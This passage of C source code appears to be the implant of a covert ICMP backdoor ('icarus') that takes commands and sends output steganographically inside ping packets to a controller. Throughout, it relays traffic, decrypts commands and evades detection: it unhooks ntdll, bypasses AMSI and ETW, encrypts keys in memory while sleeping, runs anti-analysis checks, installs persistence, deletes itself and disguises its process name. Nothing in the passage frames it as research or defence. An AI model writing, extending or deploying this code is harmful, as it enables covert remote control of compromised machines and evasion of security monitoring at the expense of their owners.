    memset(pkt, 0, sizeof(pkt));
    pkt[0] = ICMP_TYPE_ECHO;
    g_stego_seq++;

    /* ICMP ID carries 2 extra data bytes on output path */
    pkt[4] = alldata[STEGO_DATA_PER_PKT];
    pkt[5] = alldata[STEGO_DATA_PER_PKT + 1];
    pkt[6] = (g_stego_seq >> 8) & 0xFF;
    pkt[7] = g_stego_seq & 0xFF;

    stego_build_payload(pkt + 8, frame_type, alldata, STEGO_DATA_PER_PKT, g_stego_seq);

    uint16_t ck = icmp_checksum(pkt, 64);
    memcpy(pkt + 2, &ck, 2);

    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = g_daedalus_addr;
    sendto(fd, (const char *)pkt, 64, 0, (struct sockaddr *)&sa, sizeof(sa));

    if (frame_type == STEGO_FT_EOF) {
        g_stego_sending = 0;
        g_outlen = 0;
    }
}

/* ================================================================
 *  ICMP REPLY SENDER
 * ================================================================ */

static void send_icmp_reply(icarus_sock_t fd, uint32_t dst_addr,
                            uint16_t id, uint16_t seq,
                            const unsigned char *payload, int payload_len) {
    unsigned char pkt[8 + 56];
    int pkt_len = 8 + payload_len;
    if (pkt_len > (int)sizeof(pkt)) pkt_len = (int)sizeof(pkt);
    memset(pkt, 0, sizeof(pkt));
    pkt[0] = ICMP_TYPE_REPLY;
    memcpy(pkt + 4, &id, 2);
    memcpy(pkt + 6, &seq, 2);
    if (payload_len > 0) memcpy(pkt + 8, payload, pkt_len - 8);
    uint16_t ck = icmp_checksum(pkt, pkt_len);
    memcpy(pkt + 2, &ck, 2);
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = dst_addr;
    sendto(fd, (const char *)pkt, pkt_len, 0, (struct sockaddr *)&sa, sizeof(sa));
}

/* ================================================================
 *  ICMP LISTENER
 * ================================================================ */

static void icmp_listener(int debug) {
#ifdef _WIN32
    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) return;
#endif

    icarus_sock_t fd = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP);
    if (fd == ICARUS_BAD_SOCK) {
        if (debug) perror("[icarus] socket");
        return;
    }

#ifndef _WIN32
    stealth_suppress_kernel_reply();
#endif
    stego_init();
    _init_tunnel_fds();

    unsigned char buf[BUFF_SIZE], plain[BUFF_SIZE];
    long last_stego_ms = 0;
    int stego_interval_ms = 1000;

    while (1) {
        /* Ghost mode: send output pings at ~1/s with jitter */
        if (g_stego_sending) {
#ifdef _WIN32
            long now_ms = _win_monotonic_ms();
#else
            struct timespec _mts;
            clock_gettime(CLOCK_MONOTONIC, &_mts);
            long now_ms = _mts.tv_sec * 1000L + _mts.tv_nsec / 1000000L;
#endif
            if (now_ms - last_stego_ms >= stego_interval_ms) {
                int remaining = g_outlen - g_outpos;
                int burst = 1 + remaining / (STEGO_DATA_PER_PKT * 16);
                if (burst > STEGO_BURST_MAX) burst = STEGO_BURST_MAX;
                for (int bi = 0; bi < burst && g_stego_sending; bi++)
                    send_stego_output(fd);
                last_stego_ms = now_ms;
                unsigned char jr[2];
                RAND_bytes(jr, 2);
                {
                    double u = ((double)((jr[0] << 8) | jr[1]) + 1.0) / 65537.0;
                    double lambda = (double)g_stego_lambda_ms;
                    double expo = -log(u) * lambda;
                    int lo = (int)(lambda * 0.3), hi = (int)(lambda * 4.0);
                    stego_interval_ms = (int)(expo < lo ? lo : expo > hi ? hi : expo);
                    if (jr[0] < 13) stego_interval_ms += (int)(lambda) + (jr[1] * 8);
                }
            }
        }

        {
            fd_set rfds;
            FD_ZERO(&rfds);
            FD_SET(fd, &rfds);
            struct timeval sel_tv;
            sel_tv.tv_sec = g_stego_sending ? 0 : 1;
            sel_tv.tv_usec = g_stego_sending ? 200000 : 0;
#ifdef _WIN32
            if (select(0, &rfds, NULL, NULL, &sel_tv) <= 0) continue;
#else
            if (select((int)fd + 1, &rfds, NULL, NULL, &sel_tv) <= 0) continue;
#endif
        }

        int n = recv(fd, (char *)buf, BUFF_SIZE, 0);
        if (n <= 0) continue;

        icarus_ip_t   *ip   = (icarus_ip_t *)buf;
        int ip_len = ICARUS_IP_IHL(ip);
        if (n < ip_len + ICARUS_ICMP_LEN) continue;

        icarus_icmp_t *icmp = (icarus_icmp_t *)(buf + ip_len);
        if (icmp->type != ICMP_TYPE_ECHO) continue;

        unsigned char *payload     = buf + ip_len + ICARUS_ICMP_LEN;
        int            payload_len = n - ip_len - ICARUS_ICMP_LEN;

        /* Mesh relay: forward packet to relay target transparently */
        if (g_relay_target && ntohs(icmp->id) == g_relay_id) {
            unsigned char rpkt[64];
            memset(rpkt, 0, sizeof(rpkt));
            rpkt[0] = ICMP_TYPE_ECHO;
            uint16_t rid, rseq;
            RAND_bytes((unsigned char *)&rid, 2);
            RAND_bytes((unsigned char *)&rseq, 2);
            memcpy(rpkt + 4, &rid, 2);
            memcpy(rpkt + 6, &rseq, 2);
            int rpl = payload_len > 56 ? 56 : payload_len;
            if (rpl > 0) memcpy(rpkt + 8, payload, (size_t)rpl);
            uint16_t rck = icmp_checksum(rpkt, 8 + rpl);
            memcpy(rpkt + 2, &rck, 2);

            struct sockaddr_in rsa;
            memset(&rsa, 0, sizeof(rsa));
            rsa.sin_family = AF_INET;
            rsa.sin_addr.s_addr = g_relay_target;
            sendto(fd, (const char *)rpkt, (size_t)(8 + rpl), 0,
                   (struct sockaddr *)&rsa, sizeof(rsa));

            unsigned char relay_rpl[56];
            int relay_rpl_len = 0;
            for (int att = 0; att < 10; att++) {
                fd_set rf2;
                FD_ZERO(&rf2);
                FD_SET(fd, &rf2);
                struct timeval rtv = {0, 500000};
#ifdef _WIN32
                if (select(0, &rf2, NULL, NULL, &rtv) <= 0) continue;
                int rn = recv(fd, (char *)buf, BUFF_SIZE, 0);
#else
                if (select((int)fd + 1, &rf2, NULL, NULL, &rtv) <= 0) continue;
                int rn = (int)recv(fd, buf, BUFF_SIZE, 0);
#endif
                if (rn <= 0) continue;
                icarus_ip_t *rip = (icarus_ip_t *)buf;
                int rl = ICARUS_IP_IHL(rip);
                if (rn < rl + ICARUS_ICMP_LEN) continue;
                icarus_icmp_t *ri = (icarus_icmp_t *)(buf + rl);
                if (ri->type != ICMP_TYPE_REPLY) continue;
                if (ri->id != rid || ri->seq != rseq) continue;
                if (rip->saddr != g_relay_target) continue;
                relay_rpl_len = rn - rl - ICARUS_ICMP_LEN;
                if (relay_rpl_len > 56) relay_rpl_len = 56;
                if (relay_rpl_len > 0)
                    memcpy(relay_rpl, buf + rl + ICARUS_ICMP_LEN, (size_t)relay_rpl_len);
                break;
            }
            send_icmp_reply(fd, ip->saddr, icmp->id, icmp->seq,
                           relay_rpl, relay_rpl_len);
            continue;
        }

        /* Ghost mode: stego packet (ICMP ID matches key-derived ID, standard 56B payload) */
        if (ntohs(icmp->id) == g_stego_id && payload_len == STEGO_PAYLOAD_SIZE) {
            g_daedalus_addr = ip->saddr;

            /* Jitter profiling: EMA of inter-arrival time (alpha=0.3) */
            {
#ifdef _WIN32
                long _arr_ms = _win_monotonic_ms();
#else
                struct timespec _arr_ts;
                clock_gettime(CLOCK_MONOTONIC, &_arr_ts);
                long _arr_ms = _arr_ts.tv_sec * 1000L + _arr_ts.tv_nsec / 1000000L;
#endif
                if (g_last_stego_recv_ms > 0) {
                    long delta = _arr_ms - g_last_stego_recv_ms;
                    if (delta > 50 && delta < 30000)
                        g_stego_lambda_ms = (int)(g_stego_lambda_ms * 7L / 10L + delta * 3L / 10L);
                }
                g_last_stego_recv_ms = _arr_ms;
            }

            int frame_type;
            unsigned char data[STEGO_DATA_PER_PKT];
            stego_extract(payload, &frame_type, data, ntohs(icmp->seq));

            /* Echo back exact payload — DPI sees identical request/reply */
            send_icmp_reply(fd, ip->saddr, icmp->id, icmp->seq,
                           payload, payload_len);

            handle_ghost(frame_type, data, debug);
            if (g_self_destruct) self_destruct_cleanup();
            continue;
        }

        /* Fast mode: try Phase 2 decrypt */
        int pt_len = -1;
        if (payload_len >= CRYPTO_OVERHEAD + 1)
            pt_len = crypto_decrypt(payload, payload_len, plain);

        if (pt_len > 0) {
            unsigned char reply_pt[FRAME_SIZE];
            int reply_pt_len = handle_fast(plain, pt_len, debug, reply_pt);
            secure_wipe(plain, (size_t)pt_len);
            if (reply_pt_len > 0) {
                unsigned char reply_ct[CRYPTO_OVERHEAD + FRAME_SIZE];
                int ct_len = crypto_encrypt(reply_pt, reply_pt_len, reply_ct);
                if (ct_len > 0) {
                    send_icmp_reply(fd, ip->saddr, icmp->id, icmp->seq,
                                    reply_ct, ct_len);
                }
                secure_wipe(reply_pt, FRAME_SIZE);
                if (g_self_destruct) self_destruct_cleanup();
            }
            if (g_has_session && ++g_key_epoch % KEY_ROTATION_INTERVAL == 0)
                rotate_session_key();
            continue;
        }

        /* Normal ping: echo back original payload */
        send_icmp_reply(fd, ip->saddr, icmp->id, icmp->seq,
                       payload, payload_len);
    }

    icarus_closesock(fd);
#ifdef _WIN32
    WSACleanup();
#endif
}

/* ================================================================
 *  MAIN
 * ================================================================ */

#ifdef _WIN32

/* Thread pool callback — listener runs with natural ntdll!TppWorkerThread stack */
static VOID CALLBACK _win_tp_listener(PTP_CALLBACK_INSTANCE inst, PVOID ctx, PTP_WORK work) {
    (void)inst; (void)work;
    icmp_listener(*(int *)ctx);
}

static void _win_sleep_secure(DWORD ms) {
    fn_CryptProtectMemory pProtect = RCAST(fn_CryptProtectMemory,
        _resolve("crypt32.dll", H_CryptProtectMemory));
    fn_CryptUnprotectMemory pUnprotect = RCAST(fn_CryptUnprotectMemory,
        _resolve("crypt32.dll", H_CryptUnprotectMemory));

    /* DPAPI-encrypt sensitive keys during sleep — invisible to memory scanners */
    unsigned char keybuf[48];
    memcpy(keybuf, g_session_key, 32);
    memset(keybuf + 32, 0, 16);

    if (pProtect) pProtect(keybuf, 48, CRYPT_SAME_PROCESS);
    if (pProtect) pProtect(g_secret_key, (SECRET_MAX + 15) & ~15, CRYPT_SAME_PROCESS);

    Sleep(ms);

    if (pUnprotect) pUnprotect(g_secret_key, (SECRET_MAX + 15) & ~15, CRYPT_SAME_PROCESS);
    if (pUnprotect) pUnprotect(keybuf, 48, CRYPT_SAME_PROCESS);
    memcpy(g_session_key, keybuf, 32);
    secure_wipe(keybuf, sizeof(keybuf));
}

int main(int argc, char *argv[]) {
    /* Phase 1: unhook ntdll + resolve APIs (before anything touches hooked functions) */
    _win_resolve_apis();

    /* Phase 2: AMSI/ETW bypass — hardware breakpoints first (patchless), fallback to mem-patch */
    _win_install_hwbp();
    _win_patch_amsi_fallback();
    _win_patch_etw_fallback();

    int debug = 0;
    char *key_arg = NULL;
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "-d") == 0) debug = 1;
        else if (strcmp(argv[i], "-k") == 0 && i + 1 < argc)
            key_arg = argv[++i];
    }
    if (key_arg) {
        strncpy(g_secret_key, key_arg, SECRET_MAX - 1);
        g_secret_key[SECRET_MAX - 1] = '\0';
        memset(key_arg, 0, strlen(key_arg));
    } else {
        char buf[SECRET_MAX];
        DWORD rd = 0;
        HANDLE hin = pGetStdHandle ? pGetStdHandle(STD_INPUT_HANDLE)
                                   : GetStdHandle(STD_INPUT_HANDLE);
        if (pReadConsoleA)
            pReadConsoleA(hin, buf, SECRET_MAX - 1, &rd, NULL);
        else
            ReadConsoleA(hin, buf, SECRET_MAX - 1, &rd, NULL);
        buf[rd] = '\0'; buf[strcspn(buf, "\r\n")] = '\0';
        if (buf[0] == '\0') return 1;
        strncpy(g_secret_key, buf, SECRET_MAX - 1);
        secure_wipe(buf, sizeof(buf));
    }
    lock_key_pages();
    int threat = anti_analysis_check();
    if (threat == 2) { secure_wipe(g_secret_key, sizeof(g_secret_key)); return 1; }
    if (threat == 1) g_dormant = 1;
    if (!debug) {
        stealth_hide_console();
        stealth_persist();
    }
    /* Main loop: thread pool for natural call stack, DPAPI sleep encryption */
    PTP_WORK tp_work = CreateThreadpoolWork(_win_tp_listener, &debug, NULL);
    while (1) {
        if (tp_work) {
            SubmitThreadpoolWork(tp_work);
            WaitForThreadpoolWorkCallbacks(tp_work, FALSE);
        } else {
            icmp_listener(debug);
        }
        _win_sleep_secure(5000);
    }
    return 0;
}

#else /* Unix */

#define BACKOFF_INIT   5
#define BACKOFF_MAX    300

static int read_key_stdin(void) {
    char buf[SECRET_MAX];
    int from_tty = isatty(STDIN_FILENO);
    struct termios old, noecho;
    if (from_tty) {
        tcgetattr(STDIN_FILENO, &old);
        noecho = old;
        noecho.c_lflag &= ~(tcflag_t)ECHO;
        tcsetattr(STDIN_FILENO, TCSANOW, &noecho);
    }
    ssize_t rn = read(STDIN_FILENO, buf, sizeof(buf) - 1);
    if (from_tty) tcsetattr(STDIN_FILENO, TCSANOW, &old);
    if (rn <= 0) return -1;
    buf[rn] = '\0';
    buf[strcspn(buf, "\r\n")] = '\0';
    if (buf[0] == '\0') return -1;
    strncpy(g_secret_key, buf, SECRET_MAX - 1);
    g_secret_key[SECRET_MAX - 1] = '\0';
    secure_wipe(buf, sizeof(buf));
    return 0;
}

int main(int argc, char *argv[]) {
    int debug = 0;
    char *key_arg = NULL;

    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "-d") == 0) debug = 1;
        else if (strcmp(argv[i], "-k") == 0 && i + 1 < argc)
            key_arg = argv[++i];
    }

    if (key_arg) {
        strncpy(g_secret_key, key_arg, SECRET_MAX - 1);
        g_secret_key[SECRET_MAX - 1] = '\0';
        memset(key_arg, 0, strlen(key_arg));
    } else {
        if (read_key_stdin() < 0) return 1;
    }

    lock_key_pages();

    char *argv_end = argv[argc - 1] + strlen(argv[argc - 1]);
    size_t argv_total = (size_t)(argv_end - argv[0]);
    memset(argv[0], 0, argv_total);

    if (debug) {
        if (geteuid() != 0) {
            fprintf(stderr, "[icarus] need root for raw ICMP socket\n");
            return 1;
        }
        fprintf(stderr, "[icarus] debug — listening\n");
        icmp_listener(1);
        return 0;
    }

    int threat = anti_analysis_check();
    if (threat == 2) { secure_wipe(g_secret_key, sizeof(g_secret_key)); return 1; }
    if (threat == 1) g_dormant = 1;

    stealth_daemonize();
    stealth_persist();
    stealth_self_delete();
    stealth_randomize_procname(argv[0], argv_total);

    int backoff = BACKOFF_INIT;
    while (1) {
        int t = anti_analysis_check();
        if (t == 2) { secure_wipe(g_secret_key, sizeof(g_secret_key)); _exit(0); }
        if (t == 1) g_dormant = 1;

        pid_t pid = fork();
        if (pid < 0) {
            icarus_sleep(backoff);
            if (backoff < BACKOFF_MAX) backoff *= 2;
            continue;
        }
        if (pid == 0) { icmp_listener(0); _exit(0); }

        int status;
        waitpid(pid, &status, 0);
        if (!g_dormant) send_decoy_ping();

        if (WIFEXITED(status) && WEXITSTATUS(status) == 0)
            backoff = BACKOFF_INIT;
        else if (backoff < BACKOFF_MAX)
            backoff *= 2;
        icarus_sleep(backoff);
    }
    return 0;
}

#endif /* _WIN32 */
